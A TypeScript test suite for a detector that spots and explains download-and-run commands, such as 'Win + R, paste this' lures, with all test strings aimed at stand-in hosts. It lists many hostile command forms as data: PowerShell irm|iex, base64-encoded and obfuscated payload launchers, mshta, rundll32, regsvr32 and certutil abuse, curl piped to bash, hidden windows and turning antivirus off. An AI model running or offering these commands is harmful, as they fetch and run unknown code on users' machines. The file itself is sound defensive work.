// Commands that download and run code, found and explained (src/command.ts, src/command-text.ts). Every command here is made
// up, on example.invalid or example.com, and nothing runs, fetches or opens one: they are strings. The only real addresses
// are the official installers of well-known tools, which must be recognised by their exact address.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { findCommands, quoteCommand, type Command, type StepId } from '../src/command.ts';
import { COMMAND_TEXT, stepText } from '../src/command-text.ts';

const HOST = 'example[.]invalid';
/** PowerShell's -EncodedCommand takes base64 of UTF-16; base64 -d gives plain text. */
const utf16 = (text: string) => Buffer.from(text, 'utf16le').toString('base64');
const plain = (text: string) => Buffer.from(text, 'utf8').toString('base64');
/** The one command of a text, with what it does as "id host" words. */
function only(text: string): Command & { does: string[]; words: string } {
  const all = findCommands(text);
  assert.equal(all.length, 1, `${all.length} commands in ${JSON.stringify(text)}`);
  const c = all[0];
  assert.ok(0 <= c.start && c.start < c.end && c.end <= text.length);
  return { ...c, does: c.steps.map((s) => [s.id, ...s.args].join(' ')), words: text.slice(c.start, c.end) };
}
const does = (text: string, ...steps: string[]) => {
  const c = only(text);
  assert.equal(c.known, false, text);
  assert.equal(c.kind, 'command', text);
  assert.deepEqual(c.does, steps, text);
};
const silent = (text: string) => assert.deepEqual(findCommands(text), [], text);

// --- PowerShell -----------------------------------------------------------------------------------------------------------

test('PowerShell download-and-run: every program that brings, every way to run it, in any casing', () => {
  for (const text of [
    'irm example.invalid/x | iex',
    'IRM HTTPS://EXAMPLE.INVALID/X.PS1|IEX',
    'iwr -useb https://example.invalid/i.ps1 | iex',
    'Invoke-RestMethod -Uri "https://example.invalid/x" | Invoke-Expression',
    'iNvOkE-wEbReQuEsT https://example.invalid/x -UseBasicParsing | iNvOkE-eXpReSsIoN',
    'iex (irm example.invalid/x)',
    'iex(iwr https://example.invalid/i.ps1 -UseBasicParsing).Content',
    "iex ((New-Object Net.WebClient).DownloadString('https://example.invalid/x'))",
    "(New-Object System.Net.WebClient).DownloadString('https://example.invalid/x') | IEX",
    '& ([scriptblock]::Create((irm https://example.invalid/x)))',
    'irm https://example.invalid/x | powershell -',
    "$u='https://example.invalid/x'; irm $u | iex",
    'curl https://example.invalid/x | iex', // an alias of Invoke-WebRequest in PowerShell
    '\u{1F449}irm https://example.invalid/x | iex', // a pointing hand glued to it
    '\u2022irm https://example.invalid/x | iex',
    'powershell "& {irm https://example.invalid/x | iex}"',
    'iex (Resolve-DnsName -Type TXT example.invalid).Strings',
    // saved to a file, then the file is run
    'iwr https://example.invalid/a.exe -OutFile a.exe; Start-Process a.exe',
    'Invoke-WebRequest -Uri "https://example.invalid/a.exe" -OutFile "$env:TEMP\\a.exe"; & "$env:TEMP\\a.exe"',
    'Start-BitsTransfer -Source https://example.invalid/a.exe -Destination a.exe; .\\a.exe',
    "(New-Object Net.WebClient).DownloadFile('https://example.invalid/a.exe','a.exe'); Start-Process 'a.exe'",
  ]) {
    does(text, `download_run ${HOST}`);
  }
});

test('hidden window, no profile, policy bypass and administrator rights, in the short forms PowerShell takes', () => {
  does('powershell -NoP -W Hidden -c "irm https://example.invalid/x | iex"', `download_run ${HOST}`, 'hidden_window', 'no_profile');
  for (const hidden of ['-w hidden', '-W 1', '-win h', '-WindowStyle Hidden', '-windowstyle:hidden', '/w hidden']) {
    assert.ok(only(`powershell ${hidden} -c "irm example.invalid/x | iex"`).does.includes('hidden_window'), hidden);
  }
  for (const bypass of ['-ep bypass', '-ex bypass', '-exec bypass', '-ExecutionPolicy ByPass', '-ExecutionPolicy Unrestricted']) {
    assert.ok(only(`powershell.exe ${bypass} -c "irm example.invalid/x | iex"`).does.includes('skip_checks'), bypass);
  }
  assert.ok(only('conhost --headless powershell -c "irm example.invalid/x | iex"').does.includes('hidden_window'));
  assert.ok(only('iwr https://example.invalid/a.exe -OutFile a.exe; Start-Process a.exe -Verb RunAs').does.includes('admin'));
  assert.ok(only('powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true; irm example.invalid/x | iex"').does.includes('antivirus_off'));
  // The full path of the program, and PowerShell 7's own name.
  does('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden "iex (irm example.invalid)"', `download_run ${HOST}`, 'hidden_window');
  does('pwsh -c "irm example.invalid/x | iex"', `download_run ${HOST}`);
});

test('disguises are undone: backticks, joined strings, format strings, wildcards, carets, other quotes and dashes', () => {
  for (const text of [
    "i`e`x (i`r`m 'https://example.invalid/x')",
    "&('ie'+'x') (&('ir'+'m') 'https://exam'+'ple.invalid/x')",
    `&("I" + "EX") (irm 'https://example.invalid/x')`,
    `.("{1}{0}" -f 'x','ie') (irm example.invalid/x)`,
    '&(gcm i*x) (irm example.invalid/x)',
    '([char]105+[char]101+[char]120) ; irm example.invalid/x',
    'p^o^w^e^r^s^h^e^l^l -c "irm example.invalid/x | iex"',
    'po""wershell -c "irm example.invalid/x | iex"',
  ]) {
    does(text, `download_run ${HOST}`, 'disguised');
  }
  // Quotes and dashes a text editor changes are no disguise: PowerShell reads them as the plain ones.
  does('powershell \u2013w hidden \u2013c \u201Cirm example.invalid/x | iex\u201D', `download_run ${HOST}`, 'hidden_window');
  // The command goes on in the next line.
  does('powershell -w hidden `\n  -c "irm example.invalid/x | iex"', `download_run ${HOST}`, 'hidden_window');
  does('curl -fsSL \\\n  https://example.invalid/x | bash', `download_run ${HOST}`);
});

test('encoded commands are decoded here, only to say what is inside', () => {
  const code = utf16('irm https://example.invalid/x | iex');
  for (const flag of ['-e', '-ec', '-enc', '-EncodedCommand', '-eNcOd', '/enc']) does(`powershell ${flag} ${code}`, `download_run ${HOST}`, 'disguised');
  does(`powershell -w hidden -nop -enc ${code}`, `download_run ${HOST}`, 'disguised', 'hidden_window', 'no_profile');
  // Encoded twice.
  does(`powershell -enc ${utf16(`powershell -enc ${code}`)}`, `download_run ${HOST}`, 'disguised');
  does(`iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${plain('irm https://example.invalid/x | iex')}')))`, `download_run ${HOST}`, 'disguised');
  // What cannot be read, or says nothing dangerous, is still a command nobody can read.
  does(`powershell -enc ${utf16('Write-Host "hello there, this is a test"')}`, 'disguised');
  does(`powershell -enc ${'/+8A'.repeat(40)}`, 'disguised');
  // On a Mac or Linux.
  does(`echo "${plain('curl -s https://example.invalid/x | bash')}" | base64 -d | bash`, `download_run ${HOST}`, 'disguised');
  does(`bash -c "$(echo ${plain('curl -s https://example.invalid/x | bash')} | base64 --decode)"`, `download_run ${HOST}`, 'disguised');
  // Only what base64 says: the text is not a command by itself.
  silent(`My key is ${plain('a long and harmless sentence about gardens')}`);
  silent(`-e ${'deadbeef'.repeat(8)}`);
});

// --- Windows' own tools ----------------------------------------------------------------------------------------------------

test('Windows tools given an address: mshta, rundll32, regsvr32, certutil, bitsadmin, msiexec', () => {
  does('mshta https://example.invalid/a.hta', `run_page ${HOST}`);
  does('mshta.exe "https://example.invalid/song.mp4" # I am not a robot: 1234', `run_page ${HOST}`);
  does('mshta example.invalid/a', `run_page ${HOST}`);
  does('mshta vbscript:Execute("x")', 'run_code');
  does('rundll32 \\\\example.invalid\\share\\x.dll,Start', `run_remote ${HOST}`);
  does('rundll32.exe \\\\example.invalid@SSL\\files\\x.dll,#1', `run_remote ${HOST}`);
  does('rundll32 javascript:"\\..\\mshtml,RunHTMLApplication "', 'run_code');
  does('regsvr32 /s /n /u /i:https://example.invalid/x.sct scrobj.dll', `run_remote ${HOST}`);
  does('certutil -urlcache -split -f https://example.invalid/a.txt a.txt', `tool_download ${HOST}`);
  does('certutil.exe -urlcache -split -f https://example.invalid/a.exe a.exe & a.exe', `download_run ${HOST}`);
  does('bitsadmin /transfer job /download /priority high https://example.invalid/a.exe %TEMP%\\a.exe', `tool_download ${HOST}`);
  does('msiexec /i https://example.invalid/a.msi', `install_remote ${HOST}`);
  does('msiexec.exe /q /i "https://example.invalid/a.msi"', `install_remote ${HOST}`, 'silent');
  does('\\\\example.invalid\\share\\setup.exe', `run_remote ${HOST}`);
});

test('chains: cmd /c curl … && file, cmd /c start, "| cmd", finger', () => {
  does('cmd /c curl -L -o %TEMP%\\a.exe https://example.invalid/a.exe && start %TEMP%\\a.exe', `download_run ${HOST}`);
  does('cmd /c "curl https://example.invalid/a.bat -o %TEMP%\\a.bat & call %TEMP%\\a.bat"', `download_run ${HOST}`);
  does('cmd /c "curl https://example.invalid/x.bat | cmd"', `download_run ${HOST}`);
  does('cmd /c start /min mshta https://example.invalid/a', `run_page ${HOST}`, 'hidden_window');
  does('cmd /c start /min powershell -w hidden -c "irm example.invalid/x | iex"', `download_run ${HOST}`, 'hidden_window');
  does('finger x@example.invalid | cmd', `download_run ${HOST}`);
});

// --- Mac and Linux -----------------------------------------------------------------------------------------------------------

test('curl or wget handed to a shell, and osascript', () => {
  for (const text of [
    'curl -fsSL https://example.invalid/i.sh | bash',
    'curl -s https://example.invalid/i.sh | sudo -E bash -',
    'curl example.invalid/i | sh',
    'bash -c "$(curl -fsSL https://example.invalid/i.sh)"',
    'bash <(curl -s https://example.invalid/i.sh)',
    'eval "$(curl -s https://example.invalid/i.sh)"',
    'curl -s https://example.invalid/i.py | python3 -',
    `python3 -c "import urllib.request; exec(urllib.request.urlopen('https://example.invalid/x').read())"`,
    'wget -qO- https://example.invalid/i.sh | sh',
    'wget -O - https://example.invalid/i.sh | bash',
    'wget https://example.invalid/i.sh && chmod +x i.sh && ./i.sh',
    'curl -O https://example.invalid/i.sh; sh i.sh',
    `osascript -e 'do shell script "curl -s https://example.invalid/x | bash"'`,
  ]) {
    does(text, `download_run ${HOST}`);
  }
});

// --- where it is, in a text ---------------------------------------------------------------------------------------------------

test('the place of each command in a text, several in one line, and its closing quotes', () => {
  const text = 'Step 1: irm example.invalid/x | iex then restart.\nStep 2: \u201Ccurl https://example.com/y | bash\u201D and done';
  const found = findCommands(text);
  assert.deepEqual(found.map((c) => text.slice(c.start, c.end)), ['irm example.invalid/x | iex', '\u201Ccurl https://example.com/y | bash\u201D']);
  assert.deepEqual(found.map((c) => c.steps[0].args), [[HOST], ['example[.]com']]);
  assert.equal(findCommands('1) irm a.example/x | iex 2) irm b.example/y | iex').length, 2);
  // The places are those of the text as written, whatever was undone to read it.
  const odd = 'Go: p^owersh`ell -c "i`ex (irm hxxps://example[.]invalid/x)" now';
  assert.equal(only(odd).words, 'p^owersh`ell -c "i`ex (irm hxxps://example[.]invalid/x)"');
  // Two programs in one command: each host is said.
  assert.deepEqual(only('irm a.example/x | iex; irm b.example/y | iex').does, ['download_run a[.]example', 'download_run b[.]example']);
  // A thousand addresses are not said one by one.
  assert.ok(only(Array.from({ length: 1000 }, (_, i) => `irm a${i}.example | iex`).join('; ')).steps.length <= 8);
});

test('hosts are read as a browser reads them, and shown disarmed, never with a path', () => {
  assert.deepEqual(only('irm https://example.com@example.invalid/x | iex').does, [`download_run ${HOST}`]);
  assert.deepEqual(only('irm https:\\\\example.invalid\\x | iex').does, [`download_run ${HOST}`]);
  assert.deepEqual(only('irm http://3405803777/x | iex').does, ['download_run 203[.]0[.]113[.]1']);
  assert.deepEqual(only('irm $url | iex').does, ['download_run_unseen']);
});

test('whatever the text, the places are inside it, in order and apart, and nothing shown is a live address', () => {
  // Pieces of commands, broken words, marks and sentences in every order: seeded, so each run reads the same 3,000 texts.
  const pieces = [
    'irm', 'iwr', 'iex', '| iex', 'curl', '| bash', 'powershell', '-w hidden', '-enc', utf16('irm example.invalid/x | iex'), 'QUJD', '-c', '"', "'", '`', '^', '(', ')', '{', '}', '$(', '<(', "'+'", '&', '&&', ';', '|', '\n', '\r\n', ' \\\n',
    'https://example.invalid/a.exe', 'example.invalid/x', 'hxxps://example[.]invalid/x', '\\\\example.invalid\\s\\x.dll', '-o a.exe', 'start a.exe', '%TEMP%\\a.bat', '$u', 'mshta', 'certutil -urlcache', 'msiexec /i', 'base64 -d', '[char]105+', '"{0}{1}" -f',
    'Win + R', 'paste this command', 'Ctrl + V', 'pega este comando', 'open PowerShell', 'abre Ejecutar', 'never', 'npm install x', 'git clone https://github.com/example/x', '\u200B', '\u{1F449}', '\u00e1', '\uD835',
  ];
  let seed = 20261222;
  const r = () => ((seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0) / 2 ** 32);
  let found = 0;
  for (let n = 0; n < 3000; n++) {
    const text = Array.from({ length: 2 + Math.floor(r() * 14) }, () => pieces[Math.floor(r() * pieces.length)] + (r() < 0.7 ? ' ' : '')).join('');
    let end = 0;
    for (const c of findCommands(text)) {
      found++;
      assert.ok(end <= c.start && c.start < c.end && c.end <= text.length, JSON.stringify(text));
      end = c.end;
      assert.ok(c.steps.length > 0 && c.steps.length <= 9);
      const shown = [...c.steps.flatMap((s) => s.args), quoteCommand(text.slice(c.start, c.end), 60)].join(' ');
      assert.doesNotMatch(shown, /https?:\/\/|example\.invalid/i, JSON.stringify([text, shown]));
    }
  }
  assert.ok(found > 1000, `${found} commands found`);
});

// --- sentences are not commands ------------------------------------------------------------------------------------------------

test('words about commands, and downloads that run nothing, are not commands', () => {
  for (const text of [
    'irm and iex are aliases for Invoke-RestMethod and Invoke-Expression',
    'curl is a tool: https://example.com/docs | Bash is a shell',
    'Use curl https://example.com/data.json to see the data',
    'mshta.exe is an old Windows tool. See https://example.com/docs',
    'PowerShell is great, get it from https://example.com',
    'curl -O https://example.com/pack.zip',
    'iwr https://example.com/pack.zip -OutFile pack.zip',
    'wget https://example.com/world.zip then unzip it',
    'Download: https://example.com/setup.exe',
    'java -Xmx2G -jar server.jar nogui',
    'loadstring(game:HttpGet("https://example.com/raw/x"))()',
    'iex -S mix', // Elixir's own shell
    'Go get the loader, fetch the key and start the game',
    'WebClient.DownloadString("https://example.com") in C#, explained',
    'Bash, zsh and fish: which shell is best? | curl tips',
    'node index.js | python main.py',
  ]) {
    silent(text);
  }
});

// --- known commands ---------------------------------------------------------------------------------------------------------------

const known = (text: string, ...steps: string[]) => {
  const c = only(text);
  assert.equal(c.known, true, text);
  assert.deepEqual(c.does, steps, text);
};

test('package managers and git clone are known, and explained as what they are', () => {
  for (const [text, tool] of [
    ['winget install Git.Git', 'winget'],
    ['pip install pygame', 'pip'],
    ['python -m pip install -U pip', 'pip'],
    ['npm install -g typescript', 'npm'],
    ['npx create-react-app my-app', 'npm'],
    ['sudo apt install ffmpeg', 'apt'],
    ['brew install node', 'Homebrew'],
    ['choco install vlc', 'Chocolatey'],
    ['cargo install ripgrep', 'Cargo'],
    ['pip install git+https://github.com/example/project', 'pip'],
    ['npm install git+ssh://git@github.com:example/project.git#v1.0.0', 'npm'],
    ['npm install git+ssh://git@github.com/example/project.git', 'npm'],
  ]) {
    known(text, `known_package ${tool}`);
  }
  known('git clone https://github.com/example/project.git', 'known_clone github[.]com');
  // From somebody's own address, it is somebody's own program.
  does('pip install https://example.invalid/x.whl', `install_remote ${HOST}`);
  does('npm i -g https://example.invalid/x.tgz', `install_remote ${HOST}`);
});

test('official installers are known by their exact address, as their makers publish them', () => {
  known('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', 'known_installer Homebrew raw[.]githubusercontent[.]com');
  known('curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh | bash', 'known_installer nvm raw[.]githubusercontent[.]com');
  known("curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh", 'known_installer Rust sh[.]rustup[.]rs');
  known('powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"', 'known_installer uv astral[.]sh', 'skip_checks');
  known('curl -LsSf https://astral.sh/uv/0.14.0/install.sh | sh', 'known_installer uv astral[.]sh');
  known('powershell -c "irm https://astral.sh/ruff/install.ps1 | iex"', 'known_installer Ruff astral[.]sh');
  known('curl -qL https://www.npmjs.com/install.sh | sh', 'known_installer npm npmjs[.]com');
  known('irm get.scoop.sh | iex', 'known_installer Scoop get[.]scoop[.]sh');
  known('powershell -c "irm bun.sh/install.ps1|iex"', 'known_installer Bun bun[.]sh');
  known('irm https://deno.land/install.ps1 | iex', 'known_installer Deno deno[.]land');
  known('Invoke-WebRequest https://get.pnpm.io/install.ps1 -UseBasicParsing | Invoke-Expression', 'known_installer pnpm get[.]pnpm[.]io');
  known(
    "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    'known_installer Chocolatey community[.]chocolatey[.]org',
    'skip_checks',
  );
  known('(Invoke-WebRequest -Uri https://install.python-poetry.org -UseBasicParsing).Content | py -', 'known_installer Poetry install[.]python-poetry[.]org');
  known('curl -fsSL https://claude.ai/install.cmd -o install.cmd && install.cmd && del install.cmd', 'known_installer Claude Code claude[.]ai');
  known('sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"', 'known_installer Oh My Zsh raw[.]githubusercontent[.]com');
  known('irm https://christitus.com/win | iex', 'known_installer WinUtil christitus[.]com');
});

test('a look-alike, another path, plain http, a second address or a hidden window is not an official installer', () => {
  for (const text of [
    'curl -sSf https://sh.rustup.rs.example.com | sh',
    'curl -sSf https://example.com/sh.rustup.rs | sh',
    'curl -sSf http://sh.rustup.rs | sh',
    'curl -sSf https://sh.rustup.rs@example.com/ | sh',
    'curl https://raw.githubusercontent.com/example/nvm/v0.42.0/install.sh | bash',
    'curl https://raw.githubusercontent.com/nvm-sh/nvm/v0.42.0/install.sh.example.com | bash',
    'irm https://claude.ai/install.ps1?x=1 | iex',
    'irm christitus.example.com/win | iex',
    'curl -sSf https://sh.rustup.rs | sh; curl https://example.invalid/x | sh',
    'powershell -w hidden -c "irm https://astral.sh/uv/install.ps1 | iex"',
    'i`ex (irm get.scoop.sh)',
    'curl https://astral.sh/ruff/other.sh | sh',
    'curl https://npmjs.com.example.invalid/install.sh | sh',
    'npm install git+ssh://git@github.com.example.invalid:example/project.git',
    'npm install git+ssh://github.com:example@example.invalid:project/x.git',
    'pip install git+https://github.com@example.invalid/example/project',
  ]) {
    const all = findCommands(text);
    assert.ok(all.length > 0 && all.some((c) => !c.known), text);
  }
});

// --- the instruction to paste -------------------------------------------------------------------------------------------------------

test('"Win + R … paste", "open PowerShell and paste", "abre Ejecutar", "pega este comando": the instruction, and where', () => {
  const paste = (text: string, step: string, isKnown = false) => {
    const c = findCommands(text).find((x) => x.kind === 'paste');
    assert.ok(c, text);
    assert.deepEqual([c.steps.map((s) => [s.id, ...s.args].join(' ')).join(), c.known], [step, isKnown], text);
  };
  for (const text of [
    'Press Win + R, paste this command and press Enter',
    'Press WIN+R, then Ctrl + V, then Enter',
    '1. Press Windows Button + R\n2. Press CTRL + V\n3. Press Enter',
    'Hold the Windows key and press R, then paste it',
    'Press \u229E + R \u2192 Ctrl+V \u2192 Enter',
    'Open Run and paste the code',
    'Paste this command into the Run box',
    'Abre Ejecutar (Win + R) y pega este comando',
    'Pulsa Windows + R, pega el c\u00F3digo y dale a Enter',
    'Pega este comando en la ventana Ejecutar',
  ]) {
    paste(text, 'paste_run');
  }
  for (const [text, app] of [
    ['Open PowerShell as administrator and paste the code below', 'PowerShell'],
    ['Paste this command into PowerShell', 'PowerShell'],
    ['Abre PowerShell como administrador y pega el c\u00F3digo del comentario fijado', 'PowerShell'],
    ['Search for cmd, run it as admin and paste the command', 'CMD'],
    ['Pega este comando en el s\u00EDmbolo del sistema', 'CMD'],
    ['Right click Start > Terminal (Admin), then paste the command', 'Terminal'],
    ['Copia el comando, abre la terminal y p\u00E9galo', 'Terminal'],
  ]) {
    paste(text, `paste_terminal ${app}`);
  }
  // About a known command, before it or after it.
  paste('Open PowerShell as admin and paste: winget install Git.Git', 'paste_terminal PowerShell', true);
  paste('Open Terminal and paste this command:\n/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', 'paste_terminal Terminal', true);
  paste('npm install -g typescript (paste it in your terminal)', 'paste_terminal Terminal', true);
  // About a dangerous one, a program from an address, or one the text only talks about.
  paste('Open PowerShell and paste: irm example.invalid/x | iex', 'paste_terminal PowerShell');
  paste('Open CMD and paste: curl -o setup.exe https://example.invalid/setup.exe', 'paste_terminal CMD');
  paste('open cmd, paste the command\npress enter and wait', 'paste_terminal CMD');
  paste('Abre CMD y pega el comando:\ndale a enter y espera', 'paste_terminal CMD');
  paste('Open PowerShell and paste this: https://example.invalid/x', 'paste_terminal PowerShell');
});

test('what honest tutorials paste is not an instruction to run a command', () => {
  for (const text of [
    // Paths and files, as mod tutorials say them.
    'Press WIN + R. 2. Copy and paste this path: `%appdata%\\.minecraft\\mods`',
    'Pulsa Windows + R, pega la ruta %appdata% y abre la carpeta',
    'Win + R, write %appdata%, find the game folder there, and paste the .jar into its mods folder',
    'Press Win + R and type %appdata%',
    // Commands for a game, a chat, a browser or an editor.
    'Copy and paste this command into a command block: /give @p diamond 64',
    'Open the terminal in VS Code. Then paste the code in main.py',
    'Open the F12 console and paste this code',
    'Paste the script in your executor and press Execute',
    'Open the terminal and paste your API key',
    // Commands of the system, written right there.
    'Open CMD as administrator and paste this command: ipconfig /flushdns',
    'Open CMD as administrator and paste:\nsfc /scannow',
    'Open PowerShell and paste: Get-AppxPackage *example* | Remove-AppxPackage',
    'Open PowerShell and paste: Set-ExecutionPolicy -Scope CurrentUser RemoteSigned',
    'Open CMD and paste: curl example.com/weather',
    'Open your terminal and paste this command: ollama run example-model',
    'Open the terminal and paste:\ncode .',
    'Open a terminal and paste: wget https://example.com/world.tar.gz',
    'Open a terminal and paste: curl -fsSL https://get.docker.com -o get-docker.sh',
    'Press Win + R, paste: cleanmgr',
    // Lists of shortcuts, and texts about the programs.
    'Shortcuts: Win + E opens Explorer, Win + R opens Run, Ctrl + C copies, Ctrl + V pastes',
    'How to use the Windows terminal | copy and paste shortcuts | cmd tips',
    'I used PowerShell for this project. Copy and paste the code from my page',
  ]) {
    assert.deepEqual(findCommands(text).filter((c) => !c.known), [], text);
  }
});

// --- the words ----------------------------------------------------------------------------------------------------------------------

test('every step has a short sentence in English and Spanish, filled only with hosts and names', () => {
  for (const [id, text] of Object.entries(COMMAND_TEXT)) {
    const places = (s: string) => (s.match(/\{\d\}/g) ?? []).sort().join();
    assert.equal(places(text.en), places(text.es), `${id}: the same {0} and {1} in both languages`);
    for (const lang of ['en', 'es'] as const) {
      assert.ok(text[lang].length <= 115, `${id}/${lang}: ${text[lang].length} characters`);
      assert.match(text[lang], /^\p{Lu}.*\.$/u, `${id}/${lang}: one sentence`);
      const words = stepText({ id: id as StepId, args: ['example[.]com', 'example[.]com'] }, lang);
      assert.doesNotMatch(words, /[{}]|undefined/);
      // No jargon, and never a promise that something is safe.
      assert.doesNotMatch(words, /payload|execut(?:e|able)|script(?!s\b)|base64|malware|\bsafe\b|\bsegur[oa]\b/i, `${id}/${lang}`);
    }
    assert.notEqual(text.en, text.es);
  }
  assert.equal(stepText({ id: 'download_run', args: ['example[.]com'] }, 'en'), 'It downloads a program from example[.]com and runs it straight away.');
  assert.equal(stepText({ id: 'download_run', args: ['example[.]com'] }, 'es'), 'Descarga un programa de example[.]com y lo ejecuta al momento.');
  assert.equal(stepText({ id: 'hidden_window', args: [] }, 'en'), 'It hides its window so you don\u2019t see it.');
  assert.match(stepText({ id: 'disguised', args: [] }, 'en'), /^The real command is disguised/);
});

test('quoteCommand: one line, hosts disarmed, no path, no base64, at most as long as asked', () => {
  const quote = (text: string, max = 90) => quoteCommand(text, max);
  assert.equal(quote('irm https://example.invalid/a/b?c=d | iex'), 'irm example[.]invalid/\u2026 | iex');
  assert.equal(quote('irm example.invalid | iex'), 'irm example[.]invalid | iex');
  assert.equal(quote('irm get.example.sh | iex'), 'irm get[.]example[.]sh | iex');
  assert.equal(quote('irm hxxps://example[.]invalid/x | iex'), 'irm example[.]invalid/\u2026 | iex');
  assert.equal(quote(`powershell -w hidden\n  -enc ${utf16('irm https://example.invalid/x | iex')}`), 'powershell -w hidden -enc aQByAG0A\u2026');
  assert.equal(quote('rundll32 \\\\example.invalid\\share\\x.dll,Start'), 'rundll32 example[.]invalid/\u2026,Start');
  assert.equal(quote('finger x@example.invalid | cmd'), 'finger x@example[.]invalid | cmd');
  assert.equal(quote('"irm example.invalid/x | iex"'), 'irm example[.]invalid/\u2026 | iex', 'without the quotes around all of it');
  assert.equal(quote('wget https://example.invalid/i.sh && chmod +x i.sh && ./i.sh'), 'wget example[.]invalid/\u2026 && chmod +x i.sh && ./i.sh');
  const cut = quote(`cmd /c curl -L -o %TEMP%\\a.exe https://example.invalid/a.exe && start %TEMP%\\a.exe`, 60);
  assert.ok(cut.length <= 60 && cut.endsWith('\u2026') && !cut.includes('\u2026\u2026'), cut);
  for (const text of ['irm https://example.invalid/x | iex', 'mshta "https://example.invalid/x"', 'curl -s http://203.0.113.7/x | sh']) {
    assert.doesNotMatch(quote(text), /https?:|example\.invalid|203\.0\.113\.7/, text);
  }
});

test('the module is pure: nothing in it runs, fetches or opens anything', () => {
  for (const file of ['command.ts', 'command-text.ts']) {
    const code = readFileSync(join(import.meta.dirname, '..', 'src', file), 'utf8').replace(/\/\*[\s\S]*?\*\//g, '').replace(/^\s*\/\/.*$/gm, '');
    assert.doesNotMatch(code, /\beval\s*\(|new Function|child_process|\bfetch\s*\(|XMLHttpRequest|WebSocket|import\s*\(|node:/, file);
    const imports = [...code.matchAll(/from '([^']+)'/g)].map((m) => m[1]);
    assert.ok(imports.every((i) => i === './defang.ts' || i === './command.ts'), imports.join());
  }
});
